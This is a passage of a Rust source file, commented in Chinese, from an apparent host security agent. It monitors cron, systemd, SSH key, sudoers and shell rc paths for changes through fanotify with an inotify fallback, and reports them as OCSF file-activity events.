//! 敏感文件监控。持久化与提权动作大多要碰这几个地方：
//! cron（/etc/cron.*、/var/spool/cron）、at 任务（/var/spool/at）、
//! systemd unit（/etc/systemd/system）、authorized_keys（/root/.ssh、
//! /home/*/.ssh）、sudoers、账号库，以及 shell rc 持久化（各用户的
//! .bashrc/.bash_profile/.profile 与全局 /etc/profile、/etc/bash.bashrc）。
//!
//! 监控目标分两类：目录（递归，限深 MAX_DEPTH）与单文件（shell rc）。
//! 单文件目标两条路径都直接打在文件上：inotify watch 文件本体，
//! fanotify mark 也打在文件路径上（只对文件自身事件生效，不递归，
//! 目录专属的 FAN_EVENT_ON_CHILD 不打）。
//!
//! 两条采集路径，产出同构的 OCSF File System Activity（1001）事件：
//!
//! - fanotify（优先）：FAN_REPORT_FID 模式（内核 >= 5.9）覆盖建/删/改/移动，
//!   事件元数据自带肇事者 pid——回填 /proc 解析出 exe/comm/属主，
//!   让文件事件能回答"谁改的"。写入者还活着、且进程采集（eBPF / netlink）登记过它时，
//!   再从进程注册表补 GUID、命令行、平台指令与父进程，server 才能按指令豁免、按血缘判断；
//!   查不到就留空，不猜。fanotify_init 需要 CAP_SYS_ADMIN，
//!   句柄解析路径另需 CAP_DAC_READ_SEARCH（root 通常两者兼有）。
//! - inotify（兜底）：无进程上下文（那是 fanotify/audit 的领域），事件只有
//!   路径与动作——够用：这些路径上的任何写入本身就值得一条告警。
//!   启动时递归挂 watch（限深 MAX_DEPTH，防 /etc 这类大目录 watch 爆炸），
//!   运行中为新建/移入的子目录动态补挂。
//!
//! fanotify 初始化或打标失败都干净回落 inotify，绝不上报残缺数据。

use std::collections::{HashMap, HashSet};
use std::io;
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd, RawFd};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use crate::pb::AgentEvent;

use super::liveness::{Stop, Worker};
use super::registry::Known;
use super::{EventSink, username_of};

/// OCSF File System Activity
const CLASS_FILE_ACTIVITY: u32 = 1001;

/// 递归挂载的最大深度（相对监控根），防 watch/mark 数量爆炸
const MAX_DEPTH: usize = 4;

/// 启动时尚不存在的目标目录不会永远漏采：事件循环周期补扫目标根。
/// 这主要覆盖 `/var/spool/at` 这类按需创建、且父目录不在监控范围内的路径。
#[cfg(not(test))]
const TARGET_RESCAN_INTERVAL: Duration = Duration::from_secs(5);
#[cfg(test)]
const TARGET_RESCAN_INTERVAL: Duration = Duration::from_millis(100);
#[cfg(not(test))]
const EVENT_POLL_TIMEOUT_MS: i32 = 1000;
#[cfg(test)]
const EVENT_POLL_TIMEOUT_MS: i32 = 50;

/// 监控的目录清单（递归，限深 MAX_DEPTH）；不存在的路径跳过。
/// 覆盖的持久化面：cron、at 任务、systemd 服务、SSH 免密、sudoers、/etc 账号库。
const WATCH_DIRS: &[&str] = &[
    "/etc",
    "/etc/cron.d",
    "/etc/cron.daily",
    "/etc/sudoers.d",
    "/etc/ssh",
    "/etc/systemd/system",
    "/var/spool/cron",
    "/var/spool/at",
    "/root/.ssh",
];

/// 各用户家目录下要盯的 shell rc 文件（T1546.004 持久化）。
const RC_FILES: &[&str] = &[".bashrc", ".bash_profile", ".profile"];

/// 全局 shell rc 文件（/etc 递归已覆盖，仅在其未被目录清单兜住时才单挂）。
const GLOBAL_RC_FILES: &[&str] = &["/etc/profile", "/etc/bash.bashrc"];

/// inotify 事件掩码：建/改/属性/删/移入；附加 IN_ONLYDIR | IN_DONT_FOLLOW 原子拒绝符号链接替换
const EVENT_MASK: u32 = libc::IN_CREATE
    | libc::IN_MODIFY
    | libc::IN_ATTRIB
    | libc::IN_DELETE
    | libc::IN_MOVED_TO
    | libc::IN_ONLYDIR
    | libc::IN_DONT_FOLLOW;

/// 单文件目标的事件掩码：改/属性/本体删除/本体移出。
/// 目录的 IN_DELETE/IN_MOVED_TO 报的是子项，文件本体被删或被改名覆盖
/// 走的是 IN_DELETE_SELF/IN_MOVE_SELF。
const FILE_EVENT_MASK: u32 =
    libc::IN_MODIFY | libc::IN_ATTRIB | libc::IN_DELETE_SELF | libc::IN_MOVE_SELF;

/// 用户家目录父级监控掩码（inotify）：只盯子项创建与移入，用来即时发现启动后新建的 `.ssh`，
/// 不订阅普通文件修改/属性/删除，避免家目录常规读写唤醒采集器。
const PARENT_DIR_MASK: u32 =
    libc::IN_CREATE | libc::IN_MOVED_TO | libc::IN_ONLYDIR | libc::IN_DONT_FOLLOW;

/// fanotify_init 标志：FID + 目录 FID + 名字报告，事件才能还原完整路径
const FA_INIT_FLAGS: u32 = libc::FAN_CLASS_NOTIF
    | libc::FAN_CLOEXEC
    | libc::FAN_NONBLOCK
    | libc::FAN_REPORT_FID
    | libc::FAN_REPORT_DIR_FID
    | libc::FAN_REPORT_NAME;

/// fanotify mark 掩码：建/删/属性/改/移出/移入，含目录本体与子项事件
const FA_MARK_MASK: u64 = libc::FAN_CREATE
    | libc::FAN_DELETE
    | libc::FAN_ATTRIB
    | libc::FAN_MODIFY
    | libc::FAN_MOVED_FROM
    | libc::FAN_MOVED_TO
    | libc::FAN_ONDIR
    | libc::FAN_EVENT_ON_CHILD;

/// 用户家目录父级 fanotify mark 掩码：只关心直接子项创建与移入，用于发现新建的 `.ssh` 目录。
const FA_PARENT_MARK_MASK: u64 =
    libc::FAN_CREATE | libc::FAN_MOVED_TO | libc::FAN_ONDIR | libc::FAN_EVENT_ON_CHILD;

/// 单文件目标的 fanotify mark 掩码：只关心文件本体的改/属性/删/移出。
/// FAN_EVENT_ON_CHILD 是目录专属语义，打在文件上无意义；FAN_DELETE_SELF /
/// FAN_MOVE_SELF 才能看见 rc 文件被删或被编辑器"写临时文件再改名"替换。
const FA_FILE_MARK_MASK: u64 =
    libc::FAN_ATTRIB | libc::FAN_MODIFY | libc::FAN_DELETE_SELF | libc::FAN_MOVE_SELF;

/// dirs 为空时用内置的敏感目录清单（含 /home 各用户 .ssh）；非空表示按下发配置覆盖。
/// 优先 fanotify（带进程上下文），不可用时干净回落 inotify 递归监控。
pub fn spawn(agent_id: String, sink: EventSink, dirs: &[String]) -> io::Result<usize> {
    let mut targets: Vec<String> = if dirs.is_empty() {
        default_targets()
    } else {
        dirs.to_vec()
    };
    // 自检目录随监控目标一起挂上，活性检测改写其中的文件确认通道活着（事件按路径认出、不上报）
    let canary = super::liveness::canary_dir();
    targets.extend(canary.map(str::to_string));
    let (worker, n, initial_backend) = start_with_backend(&agent_id, &sink, &targets, true)?;
    match canary {
        // 静默重建走同一条路：重新 fanotify_init / inotify_init 并挂上全部目标。
        // 新挂上的目标不补报已有文件（那是 backfill，只给运行中新出现的目录做），不会把整片目录当新建；
        // 若 fanotify 在 LXC 等容器环境下可初始化但自检连续收不到事件，第 2 次重建起自动回落 inotify。
        Some(dir) => {
            let mut last_backend = initial_backend;
            let mut fanotify_silent_rebuilds: u32 = 0;
            super::liveness::spawn(
                sink.clone(),
                &super::liveness::FILES,
                move || super::liveness::probe_files(dir),
                worker,
                move || {
                    let prefer_fanotify =
                        should_prefer_fanotify_on_rebuild(last_backend, fanotify_silent_rebuilds);
                    if last_backend == Backend::Fanotify && !prefer_fanotify {
                        eprintln!(
                            "文件监控: fanotify 连续自检收不到事件，自动回落 inotify 递归监控"
                        );
                    }
                    let (w, _, backend) =
                        start_with_backend(&agent_id, &sink, &targets, prefer_fanotify)
                            .map_err(|e| e.to_string())?;
                    if backend == Backend::Fanotify {
                        fanotify_silent_rebuilds = fanotify_silent_rebuilds.saturating_add(1);
                    } else {
                        fanotify_silent_rebuilds = 0;
                    }
                    last_backend = backend;
                    Ok(w)
                },
            )
        }
        None => worker.detach(),
    }
    Ok(n)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Backend {
    Fanotify,
    Inotify,
}

/// 静默重建时是否继续优先尝试 fanotify：首次重建给瞬时故障一次机会，连续第二次静默则回落 inotify。
fn should_prefer_fanotify_on_rebuild(last: Backend, fanotify_silent_rebuilds: u32) -> bool {
    match last {
        Backend::Fanotify => fanotify_silent_rebuilds == 0,
        Backend::Inotify => false,
    }
}

/// 起一个监控实例：prefer_fanotify 为真时优先 fanotify，不行回落 inotify。返回实例、盯上的目录数与实际后端
fn start_with_backend(
    agent_id: &str,
    sink: &EventSink,
    targets: &[String],
    prefer_fanotify: bool,
) -> io::Result<(Worker, usize, Backend)> {
    let (agent_id, sink) = (agent_id.to_string(), sink.clone());
    if prefer_fanotify {
        match fa_setup(targets) {
            Ok((st, n)) => {
                eprintln!("文件监控: fanotify 递归盯 {n} 个目录（含进程上下文）");
                sink.capability(
                    "files",
                    "fanotify",
                    if n > 0 { "active" } else { "degraded" },
                );
                let worker = Worker::spawn(move |stop| {
                    fa_run(st, &agent_id, &sink, stop);
                    // 被叫停是重建，新实例会自报状态
                    if !stop.requested() {
                        sink.capability("files", "fanotify", "unavailable");
                    }
                });
                return Ok((worker, n, Backend::Fanotify));
            }
            Err(e) => {
                eprintln!("fanotify 不可用（{e}），回落 inotify 递归监控");
            }
        }
    }
    let (fd, watched, truncated_roots) =
        ino_init(targets).inspect_err(|_| sink.capability("files", "inotify", "unavailable"))?;
    let n = watched.len();
    sink.capability("files", "inotify", "degraded");
    let targets = targets.to_vec();
    let worker = Worker::spawn(move |stop| {
        ino_run(
            fd,
            watched,
            truncated_roots,
            targets,
            &agent_id,
            &sink,
            stop,
        );
        if !stop.requested() {
            sink.capability("files", "inotify", "unavailable");
        }
    });
    Ok((worker, n, Backend::Inotify))
}

/// 内置清单 + /home 下各用户的 .ssh（无论启动时 .ssh 是否已存在均纳入目标，配合家目录父级监控即时补挂）
/// + shell rc 单文件目标（/root 与各 /home 用户存在的 rc 文件，及全局 rc）。
fn default_targets() -> Vec<String> {
    let mut targets: Vec<String> = WATCH_DIRS.iter().map(|s| s.to_string()).collect();
    let users: Vec<String> = std::fs::read_dir("/home")
        .map(|rd| {
            rd.flatten()
                .filter_map(|e| {
                    e.file_type()
                        .ok()
                        .filter(|ft| ft.is_dir())
                        .and_then(|_| e.file_name().into_string().ok())
                })
                .collect()
        })
        .unwrap_or_default();
    for p in home_ssh_dirs(&users) {
        if !targets.contains(&p) {
            targets.push(p);
        }
    }
    for p in super::sshkeys::extra_watch_dirs() {
        if !covered_by_dirs(&p, &targets) && !targets.contains(&p) {
            targets.push(p);
        }
    }
    for p in rc_file_candidates(&users) {
        // 已被目录清单递归覆盖的文件（如 /etc 下的全局 rc）不再单挂，
        // 否则同一改动会由目录 watch 与文件 watch 各报一条
        if std::path::Path::new(&p).is_file() && !covered_by_dirs(&p, &targets) {
            targets.push(p);
        }
    }
    targets
}

/// 提取 `.ssh` 目标根的父目录（即用户家目录）：启动时 `~/.ssh` 尚不存在（或运行中被删重建）时，
/// 靠家目录上的轻量目录创建监控发现 `.ssh` 新建并当场补挂。
fn ssh_parent_dirs(targets: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for t in targets {
        let trimmed = t.trim_end_matches('/');
        if !trimmed.ends_with("/.ssh") {
            continue;
        }
        let Some(parent) = std::path::Path::new(trimmed).parent() else {
            continue;
        };
        let p = parent.to_string_lossy();
        if p.is_empty() || p == "/" || covered_by_dirs(&p, targets) {
            continue;
        }
        let p_owned = p.into_owned();
        if !out.contains(&p_owned) {
            out.push(p_owned);
        }
    }
    out
}

/// /home 下的用户名 -> 各自的 .ssh 路径
fn home_ssh_dirs(users: &[String]) -> Vec<String> {
    users.iter().map(|u| format!("/home/{u}/.ssh")).collect()
}

/// shell rc 单文件监控的候选清单：/root 与各 /home 用户的 rc 文件 + 全局 rc。
/// 只在启动时枚举一次：之后新建的用户/rc 文件不补挂（与 .ssh 枚举的口径一致）。
fn rc_file_candidates(users: &[String]) -> Vec<String> {
    let mut out: Vec<String> = GLOBAL_RC_FILES.iter().map(|s| s.to_string()).collect();
    let homes =
        std::iter::once("/root".to_string()).chain(users.iter().map(|u| format!("/home/{u}")));
    for home in homes {
        for rc in RC_FILES {
            out.push(format!("{home}/{rc}"));
        }
    }
    out
}

/// path 是否已被目录目标在限深内递归覆盖（纯字符串判断，给单文件目标去重）。
/// 调用时 targets 里还没有文件目标，rel_depth 的根只会是目录。
fn covered_by_dirs(path: &str, targets: &[String]) -> bool {
    rel_depth(targets, path).is_some_and(|d| d <= MAX_DEPTH)
}

/// 全局 watch / mark 总预算上限，所有监控根与动态补挂目录共享，防打爆 inotify/fanotify 上限或内存。
const MAX_TOTAL_WATCHES: usize = 4096;

/// 以 `O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC` 打开真实目录，原子拒绝符号链接与非目录。
fn open_dir_nofollow(path: &str) -> io::Result<OwnedFd> {
    let c = std::ffi::CString::new(path)
        .map_err(|_| io::Error::new(io::ErrorKind::InvalidInput, "目录路径含 NUL 字节"))?;
    let flags = libc::O_RDONLY | libc::O_DIRECTORY | libc::O_NOFOLLOW | libc::O_CLOEXEC;
    // SAFETY: c 是调用期间存活的 NUL 结尾 CString；返回值 < 0 时立刻返回错误，成功时交给 OwnedFd 独占关闭。
    let fd = unsafe { libc::open(c.as_ptr(), flags) };
    if fd < 0 {
        return Err(io::Error::last_os_error());
    }
    // SAFETY: fd >= 0 是刚打开的新目录描述符，此处之外无人持有。
    Ok(unsafe { OwnedFd::from_raw_fd(fd) })
}

/// 收集 root 及其子目录（含 root，root 深度为 0），最深 max_depth 层，最多收集 `remaining` 个新目录。
/// 返回 `(待新增的目录列表, 是否因预算不足被截断)`。
/// `already_watched` 为 true 的目录只递归遍历其子目录，不重复计入 `remaining` 预算，以便截断后补挂。
fn collect_subdirs_filtered(
    root: &str,
    max_depth: usize,
    remaining: usize,
    already_watched: impl FnMut(&str) -> bool,
) -> (Vec<String>, bool) {
    let (out, truncated, _) = collect_subdirs_tracked(root, max_depth, remaining, already_watched);
    (out, truncated)
}

fn collect_subdirs_tracked(
    root: &str,
    max_depth: usize,
    remaining: usize,
    mut already_watched: impl FnMut(&str) -> bool,
) -> (Vec<String>, bool, usize) {
    let root_clean = root.trim_end_matches('/');
    let root_path = if root_clean.is_empty() {
        "/"
    } else {
        root_clean
    };
    // 先原子确认 root 本身是真实目录（拒绝软链与不存在路径）
    if open_dir_nofollow(root_path).is_err() {
        return (Vec::new(), false, 0);
    }

    let root_new = !already_watched(root_path);
    if root_new && remaining == 0 {
        return (Vec::new(), true, 0);
    }

    let mut out = Vec::new();
    let mut truncated = false;
    let mut pending_new = usize::from(root_new);
    let mut stack = vec![(root_path.to_string(), 0usize, root_new)];
    let mut peak_stack = stack.len();
    while let Some((dir, depth, is_new)) = stack.pop() {
        if is_new {
            pending_new = pending_new.saturating_sub(1);
        }
        let Ok(dir_fd) = open_dir_nofollow(&dir) else {
            continue;
        };
        if is_new {
            if out.len() >= remaining {
                truncated = true;
                continue;
            }
            out.push(dir.clone());
        }
        if depth >= max_depth {
            continue;
        }
        // 通过已打开的真实目录 fd 枚举子项，防路径在检查与读取之间被替换为软链
        let fd_path = format!("/proc/self/fd/{}", dir_fd.as_raw_fd());
        if let Ok(rd) = std::fs::read_dir(&fd_path) {
            for e in rd.flatten() {
                // DirEntry::file_type 不跟随符号链接，防软链逃逸或环路
                if e.file_type().is_ok_and(|t| t.is_dir()) {
                    let Some(name) = e.file_name().into_string().ok() else {
                        continue;
                    };
                    let child = if dir == "/" {
                        format!("/{name}")
                    } else {
                        format!("{dir}/{name}")
                    };
                    let child_new = !already_watched(&child);
                    if child_new {
                        // 压栈前检查已收集数与栈中待收集数，达到剩余预算立即停压，防宽目录把海量孩子压进 stack
                        if out.len() + pending_new >= remaining {
                            truncated = true;
                            break;
                        }
                        pending_new += 1;
                    } else if out.len() + pending_new >= remaining {
                        continue;
                    }
                    stack.push((child, depth + 1, child_new));
                    peak_stack = peak_stack.max(stack.len());
                }
            }
        }
    }
    (out, truncated, peak_stack)
}

#[cfg(test)]
fn collect_subdirs(root: &str, max_depth: usize, max_dirs: usize) -> (Vec<String>, bool) {
    collect_subdirs_filtered(root, max_depth, max_dirs, |_| false)
}

/// 定位 path 所属的最浅监控根，用于在动态子目录触发预算截断时标记对应根以便后续补挂。
fn owning_root<'a>(roots: &'a [String], path: &str) -> Option<&'a str> {
    let path = path.trim_end_matches('/');
    roots
        .iter()
        .map(String::as_str)
        .filter(|root| {
            let root = root.trim_end_matches('/');
            !root.is_empty()
                && (path == root
                    || path
                        .strip_prefix(root)
                        .is_some_and(|rest| rest.starts_with('/')))
        })
        .min_by_key(|root| root.len())
}

/// path 相对各监控根的深度（取最浅；等于目标根本身为 0），不在任何根下返回 None。
/// 用于运行中给动态出现的目标根（如新建的 ~/.ssh）与子目录核算剩余递归预算。
fn rel_depth(roots: &[String], path: &str) -> Option<usize> {
    let path = path.trim_end_matches('/');
    roots
        .iter()
        .filter_map(|root| {
            let root = root.trim_end_matches('/');
            if root.is_empty() {
                return None;
            }
            if path == root {
                return Some(0);
            }
            path.strip_prefix(root)
                .and_then(|rest| rest.strip_prefix('/'))
                .map(|rest| rest.matches('/').count() + 1)
        })
        .min()
}

// ---------------- inotify 路径（兜底，无进程上下文） ----------------

/// inotify 监控表项。目录 watch 的事件要带子项名拼路径；
/// 单文件 watch 的事件直接落在文件本体上（name 恒为空），路径即目标本身；
/// parent_only 仅挂载在用户家目录上用于发现 `.ssh` 新建，不上报家目录下无关普通文件。
#[derive(Clone)]
struct WatchEntry {
    path: String,
    is_file: bool,
    parent_only: bool,
}

/// 初始化 inotify：目录目标递归挂 watch（限深且受全局总预算约束），单文件目标直接挂文件本体，
/// `.ssh` 的父目录（用户家目录）挂轻量目录创建 watch。返回 (fd, wd -> 监控表项, 发生过截断的根集合)。
fn ino_init(targets: &[String]) -> io::Result<(RawFd, HashMap<i32, WatchEntry>, HashSet<String>)> {
    ino_init_with_budget(targets, MAX_TOTAL_WATCHES)
}

fn ino_init_with_budget(
    targets: &[String],
    budget: usize,
) -> io::Result<(RawFd, HashMap<i32, WatchEntry>, HashSet<String>)> {
    // SAFETY: 纯 FFI 调用，只传整数标志，不涉及指针；返回值在下面检查 < 0。
    let fd = unsafe { libc::inotify_init1(libc::IN_CLOEXEC) };
    if fd < 0 {
        return Err(io::Error::last_os_error());
    }
    let mut watched = HashMap::new();
    let mut truncated_roots = HashSet::new();
    for root in targets {
        if std::path::Path::new(root).is_file() {
            ino_add_file(fd, root, budget, &mut watched);
        } else {
            let (_, truncated) = ino_add_tree(fd, root, MAX_DEPTH, budget, &mut watched);
            if truncated {
                eprintln!(
                    "文件监控: inotify 监控数触及总预算（{budget}），{root} 存在未挂全的子目录，将在有余量时补挂"
                );
                truncated_roots.insert(root.clone());
            }
        }
    }
    for parent in ssh_parent_dirs(targets) {
        ino_add_parent(fd, &parent, budget, &mut watched);
    }
    if watched.is_empty() {
        // SAFETY: fd 是上面 inotify_init1 刚返回的有效 fd，尚未交给任何人，出错返回前关掉，之后不再使用。
        unsafe { libc::close(fd) };
        return Err(io::Error::new(io::ErrorKind::NotFound, "没有可监控的目标"));
    }
    Ok((fd, watched, truncated_roots))
}

/// 给 root 及其限深内的子目录挂上 watch（受全局总预算 `budget` 约束），
/// 返回 `(这次新挂上的目录, 是否因预算不足被截断)`。
fn ino_add_tree(
    fd: RawFd,
    root: &str,
    max_depth: usize,
    budget: usize,
    watched: &mut HashMap<i32, WatchEntry>,
) -> (Vec<String>, bool) {
    let existing: HashSet<String> = watched
        .values()
        .filter(|e| !e.parent_only && !e.is_file)
        .map(|e| e.path.clone())
        .collect();
    let remaining = budget.saturating_sub(watched.len());
    let (dirs, truncated) =
        collect_subdirs_filtered(root, max_depth, remaining, |p| existing.contains(p));
    let mut fresh = Vec::new();
    for dir in dirs {
        let Ok(c) = std::ffi::CString::new(dir.as_str()) else {
            continue;
        };
        // SAFETY: fd 是调用方持有的有效 inotify fd；c 是 NUL 结尾的 CString，调用期间一直存活，内核只读路径。
        let wd = unsafe { libc::inotify_add_watch(fd, c.as_ptr(), EVENT_MASK) };
        if wd >= 0 && watched.get(&wd).is_none_or(|e| e.parent_only) {
            fresh.push(dir.clone());
            watched.insert(
                wd,
                WatchEntry {
                    path: dir,
                    is_file: false,
                    parent_only: false,
                },
            );
        }
    }
    (fresh, truncated)
}

/// 给 `.ssh` 的父目录（用户家目录）挂轻量 watch，仅发现子目录新建/移入。
fn ino_add_parent(fd: RawFd, dir: &str, budget: usize, watched: &mut HashMap<i32, WatchEntry>) {
    if watched.len() >= budget || watched.values().any(|entry| entry.path == dir) {
        return;
    }
    let Ok(c) = std::ffi::CString::new(dir) else {
        return;
    };
    // SAFETY: 同 ino_add_tree：fd 是有效 inotify fd，c 是调用期间存活的 NUL 结尾 CString。
    let wd = unsafe { libc::inotify_add_watch(fd, c.as_ptr(), PARENT_DIR_MASK) };
    if wd >= 0 && !watched.contains_key(&wd) {
        watched.insert(
            wd,
            WatchEntry {
                path: dir.to_string(),
                is_file: false,
                parent_only: true,
            },
        );
    }
}

/// 给单个文件挂 watch（shell rc 等单文件目标）。
fn ino_add_file(fd: RawFd, path: &str, budget: usize, watched: &mut HashMap<i32, WatchEntry>) {
    if watched.len() >= budget && !watched.values().any(|e| e.is_file && e.path == path) {
        return;
    }
    let Ok(c) = std::ffi::CString::new(path) else {
        return;
    };
    // SAFETY: 同 ino_add_tree：fd 是有效 inotify fd，c 是调用期间存活的 NUL 结尾 CString。
    let wd = unsafe { libc::inotify_add_watch(fd, c.as_ptr(), FILE_EVENT_MASK) };
    if wd >= 0 {
        watched.insert(
            wd,
            WatchEntry {
                path: path.to_string(),
                is_file: true,
                parent_only: false,
            },
        );
    }
}

fn ino_run(
    fd: RawFd,
    mut watched: HashMap<i32, WatchEntry>,
    mut truncated_roots: HashSet<String>,
    roots: Vec<String>,
    agent_id: &str,
    sink: &EventSink,
    stop: &Stop,
) {
    // 单条 inotify_event 最大 sizeof(event) + NAME_MAX + 1，缓冲区放宽裕些
    let mut buf = [0u8; 16384];
    let mut last_rescan = Instant::now();
    loop {
        if stop.requested() {
            // SAFETY: fd 由本函数独占（ino_init 打开后按值移交进来），关闭后立即 return，不会再用或重复关闭。
            unsafe { libc::close(fd) };
            return;
        }
        let mut pfd = libc::pollfd {
            fd,
            events: libc::POLLIN,
            revents: 0,
        };
        // SAFETY: &mut pfd 指向栈上单个 pollfd，nfds 传 1 与之相符，poll 只在调用期间读写它。
        let prc = unsafe { libc::poll(&mut pfd, 1, EVENT_POLL_TIMEOUT_MS) };
        if prc < 0 {
            if io::Error::last_os_error().raw_os_error() == Some(libc::EINTR) {
                continue;
            }
            // SAFETY: fd 由本函数独占（ino_init 打开后按值移交进来），关闭后立即 return，不会再用或重复关闭。
            unsafe { libc::close(fd) };
            return;
        }
        if last_rescan.elapsed() >= TARGET_RESCAN_INTERVAL {
            let fresh = ino_reconcile(
                fd,
                &roots,
                &mut watched,
                &mut truncated_roots,
                MAX_TOTAL_WATCHES,
            );
            last_rescan = Instant::now();
            if !backfill(&fresh, agent_id, sink) {
                // SAFETY: 同上：关闭独占的 fd 后立即 return。
                unsafe { libc::close(fd) };
                return;
            }
        }
        if prc == 0 {
            continue;
        }
        // SAFETY: buf 是栈上独占的可写数组，长度如实传 buf.len()，内核最多写这么多字节；fd 此时仍有效。
        let n = unsafe { libc::read(fd, buf.as_mut_ptr().cast(), buf.len()) };
        if n <= 0 {
            // SAFETY: 同上：关闭独占的 fd 后立即 return。
            unsafe { libc::close(fd) };
            return;
        }
        let mut off = 0usize;
        while off + std::mem::size_of::<libc::inotify_event>() <= n as usize {
            // SAFETY: 循环条件保证 off + size_of::<inotify_event>() ≤ n ≤ buf.len()，事件头完整落在
            // 本次 read 写入的已初始化字节内；inotify_event 只含整数字段，任意字节都是合法值。
            // buf 是 [u8; N]，只保证 1 字节对齐，所以按值非对齐读出，不取引用。
            let ev = unsafe {
                buf.as_ptr()
                    .add(off)
                    .cast::<libc::inotify_event>()
                    .read_unaligned()
            };
            let name_off = off + std::mem::size_of::<libc::inotify_event>();
            let Some(end) = name_off
                .checked_add(ev.len as usize)
                .filter(|&end| end <= n as usize)
            else {
                break;
            };
            let name = std::str::from_utf8(&buf[name_off..end])
                .unwrap_or("")
                .trim_end_matches('\0');
            off = end;

            // watch 被内核摘除（目标已删），清理映射防泄漏。
            // 单文件目标若此刻已重建（编辑器"写临时文件再改名"的替换模式），
            // 顺势补挂；删后未重建的只能等下次启动再盯，是已知缺口。
            if ev.mask & libc::IN_IGNORED != 0 {
                if let Some(entry) = watched.remove(&ev.wd)
                    && entry.is_file
                    && std::path::Path::new(&entry.path).is_file()
                {
                    ino_add_file(fd, &entry.path, MAX_TOTAL_WATCHES, &mut watched);
                }
                continue;
            }
            let Some(entry) = watched.get(&ev.wd).cloned() else {
                continue;
            };
            // 单文件 watch：事件落在本体上，inotify 不给子项名，路径即目标
            if entry.is_file {
                if super::liveness::files_pulse(&entry.path) {
                    continue;
                }
                if !sink.send(file_event(agent_id, &entry.path, ino_activity(ev.mask))) {
                    // SAFETY: 同上：关闭独占的 fd 后立即 return。
                    unsafe { libc::close(fd) };
                    return;
                }
                continue;
            }
            if name.is_empty() {
                continue;
            }
            let path = format!("{}/{}", entry.path.trim_end_matches('/'), name);
            if ev.mask & libc::IN_ISDIR != 0 {
                // 新建/移入的子目录（含家目录下新建的 .ssh 目标根）动态补挂 watch；目录本体的事件不上报
                if ev.mask & (libc::IN_CREATE | libc::IN_MOVED_TO) != 0
                    && let Some(d) = rel_depth(&roots, &path)
                    && d <= MAX_DEPTH
                {
                    super::sshkeys::notify_if_relevant(&path);
                    let (fresh, truncated) =
                        ino_add_tree(fd, &path, MAX_DEPTH - d, MAX_TOTAL_WATCHES, &mut watched);
                    if truncated
                        && let Some(owner) = owning_root(&roots, &path)
                        && truncated_roots.insert(owner.to_string())
                    {
                        eprintln!(
                            "文件监控: 动态补挂 {path} 触及总预算（{MAX_TOTAL_WATCHES}），已标记 {owner} 待余量补挂"
                        );
                    }
                    if !backfill(&fresh, agent_id, sink) {
                        // SAFETY: 同上：关闭独占的 fd 后立即 return。
                        unsafe { libc::close(fd) };
                        return;
                    }
                }
                continue;
            }
            if entry.parent_only {
                continue;
            }
            if super::liveness::files_pulse(&path) {
                continue;
            }
            if !sink.send(file_event(agent_id, &path, ino_activity(ev.mask))) {
                // SAFETY: 同上：关闭独占的 fd 后立即 return。
                unsafe { libc::close(fd) };
                return;
            }
        }
    }
}

/// 给启动时不存在、删除后重建、或之前因预算满而截断的目标根补挂 watch，返回新挂上的目录。
/// 未截断且已存在的根不重复扫描；截断过的根在有余量时会继续补挂，完整挂齐后清除截断标记。
fn ino_reconcile(
    fd: RawFd,
    roots: &[String],
    watched: &mut HashMap<i32, WatchEntry>,
    truncated_roots: &mut HashSet<String>,
    budget: usize,
) -> Vec<String> {
    let mut fresh = Vec::new();
    for root in roots {
        let was_truncated = truncated_roots.contains(root);
        let root_watched = watched
            .values()
            .any(|entry| !entry.parent_only && entry.path == *root);
        if root_watched && !was_truncated {
            continue;
        }
        if std::path::Path::new(root).is_file() {
            ino_add_file(fd, root, budget, watched);
            truncated_roots.remove(root);
        } else if open_dir_nofollow(root).is_ok() {
            let (added, truncated) = ino_add_tree(fd, root, MAX_DEPTH, budget, watched);
            fresh.extend(added);
            if truncated {
                truncated_roots.insert(root.clone());
            } else {
                truncated_roots.remove(root);
            }
        }
    }
    for parent in ssh_parent_dirs(roots) {
        ino_add_parent(fd, &parent, budget, watched);
    }
    fresh
}

/// inotify mask -> OCSF File Activity：1 Create / 3 Update / 4 Delete
fn ino_activity(mask: u32) -> u8 {
    match () {
        _ if mask & (libc::IN_CREATE | libc::IN_MOVED_TO) != 0 => 1,
        _ if mask & (libc::IN_DELETE | libc::IN_DELETE_SELF | libc::IN_MOVE_SELF) != 0 => 4,
        _ => 3,
    }
}

// ---------------- fanotify 路径（优先，带进程上下文） ----------------

/// fanotify 运行状态：事件 fd、监控根（算深度用）、fsid -> 挂载点 fd 缓存、截断根集合。
struct FaState {
    fd: RawFd,
    roots: Vec<String>,
    marked: HashSet<String>,
    parent_marked: HashSet<String>,
    truncated_roots: HashSet<String>,
    mounts: HashMap<(i32, i32), RawFd>,
    warned_overflow: bool,
    warned_resolve: bool,
}

/// 初始化 fanotify：目录目标递归打标（限深且受全局总预算约束），单文件目标直接打在文件上，
/// `.ssh` 的父目录（用户家目录）打轻量目录创建标。
/// 需要 CAP_SYS_ADMIN；内核 < 5.9 不支持 FAN_REPORT_NAME 会在 fanotify_init
/// 直接 EINVAL。非特权容器里能初始化、能打标，但无权按句柄还原路径，收到的事件全得丢，
/// 所以先试一次。任何失败都由调用方回落 inotify。
fn fa_setup(targets: &[String]) -> io::Result<(FaState, usize)> {
    // SAFETY: 纯 FFI 调用，只传整数标志，不涉及指针；返回值在下面检查 < 0。
    let fd =
        unsafe { libc::fanotify_init(FA_INIT_FLAGS, (libc::O_RDONLY | libc::O_CLOEXEC) as u32) };
    if fd < 0 {
        return Err(io::Error::last_os_error());
    }
    if let Err(e) = fa_check_resolve(targets) {
        // SAFETY: fd 是上面 fanotify_init 刚返回的有效 fd，尚未放进 FaState，出错返回前关掉，之后不再使用。
        unsafe { libc::close(fd) };
        return Err(e);
    }
    let mut n = 0;
    let mut marked = HashSet::new();
    let mut parent_marked = HashSet::new();
    let mut truncated_roots = HashSet::new();
    for root in targets {
        if std::path::Path::new(root).is_file() {
            n += fa_mark_file(fd, root, MAX_TOTAL_WATCHES, &mut marked, &parent_marked);
        } else {
            let (added, truncated) = fa_mark_tree(
                fd,
                root,
                MAX_DEPTH,
                MAX_TOTAL_WATCHES,
                &mut marked,
                &parent_marked,
            );
            n += added.len();
            if truncated {
                eprintln!(
